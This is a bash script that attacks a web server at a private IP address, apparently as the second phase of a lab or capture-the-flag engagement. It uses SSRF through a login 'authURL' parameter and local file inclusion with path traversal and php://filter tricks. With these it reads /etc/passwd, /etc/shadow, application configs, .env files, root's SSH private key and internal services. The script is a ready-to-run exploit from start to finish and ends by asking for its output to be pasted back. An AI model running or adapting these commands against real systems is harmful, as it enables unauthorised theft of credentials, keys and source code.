#!/bin/bash
TARGET="192.168.71.117"

echo "=========================================="
echo "  PHASE 2A — SSRF on port 5000 /login"
echo "=========================================="

echo ""
echo "[*] Check /login page source (find authURL param)..."
curl -s http://$TARGET:5000/login

echo ""
echo "-------------------------------------------"
echo "[*] SSRF — file:///etc/passwd"
curl -s "http://$TARGET:5000/login?authURL=file:///etc/passwd"

echo ""
echo "-------------------------------------------"
echo "[*] SSRF — file:///etc/shadow"
curl -s "http://$TARGET:5000/login?authURL=file:///etc/shadow"

echo ""
echo "-------------------------------------------"
echo "[*] SSRF — POST method (in case GET doesn't work)"
curl -s -X POST "http://$TARGET:5000/login" -d "authURL=file:///etc/passwd"
curl -s -X POST "http://$TARGET:5000/login" --json '{"authURL":"file:///etc/passwd"}'

echo ""
echo "-------------------------------------------"
echo "[*] SSRF — read app configs"
for f in \
  /var/www/html/config.php \
  /var/www/html/index.php \
  /var/www/html/reserve.php \
  /opt/app/.env \
  /opt/app/config.py \
  /opt/app/app.py \
  /etc/apache2/sites-enabled/000-default.conf \
  /home \
  /root/.ssh/id_rsa; do
  echo ""
  echo "[*] SSRF => file://$f"
  curl -s "http://$TARGET:5000/login?authURL=file://$f"
done

echo ""
echo "-------------------------------------------"
echo "[*] SSRF — hit internal services"
curl -s "http://$TARGET:5000/login?authURL=http://127.0.0.1/"
echo ""
curl -s "http://$TARGET:5000/login?authURL=http://127.0.0.1:5000/"
echo ""
curl -s "http://$TARGET:5000/login?authURL=http://127.0.0.1:8080/"

echo ""
echo "=========================================="
echo "  PHASE 2B — LFI on port 80 /reserve.php"
echo "=========================================="

echo ""
echo "[*] Basic LFI tests..."
echo "--- reservation=/etc/passwd ---"
curl -s "http://$TARGET/reserve.php?reservation=/etc/passwd"
echo ""
echo "--- reservation=../../../etc/passwd ---"
curl -s "http://$TARGET/reserve.php?reservation=../../../etc/passwd"
echo ""
echo "--- reservation=....//....//....//etc/passwd ---"
curl -s "http://$TARGET/reserve.php?reservation=....//....//....//etc/passwd"

echo ""
echo "[*] PHP filter — base64 encode config.php"
curl -s "http://$TARGET/reserve.php?reservation=php://filter/convert.base64-encode/resource=config.php"

echo ""
echo "[*] PHP filter — base64 encode reserve.php"
curl -s "http://$TARGET/reserve.php?reservation=php://filter/convert.base64-encode/resource=reserve.php"

echo ""
echo "[*] PHP filter — base64 encode index.php"
curl -s "http://$TARGET/reserve.php?reservation=php://filter/convert.base64-encode/resource=index.php"

echo ""
echo "[*] PHP filter — base64 encode db.php"
curl -s "http://$TARGET/reserve.php?reservation=php://filter/convert.base64-encode/resource=db.php"

echo ""
echo "[*] PHP filter — /etc/passwd via absolute path"
curl -s "http://$TARGET/reserve.php?reservation=php://filter/convert.base64-encode/resource=/etc/passwd"

echo ""
echo "=========================================="
echo "[*] Also check /forgot-password on 5000"
echo "=========================================="
curl -s http://$TARGET:5000/forgot-password

echo ""
echo "[*] Phase 2 done. Paste output back."
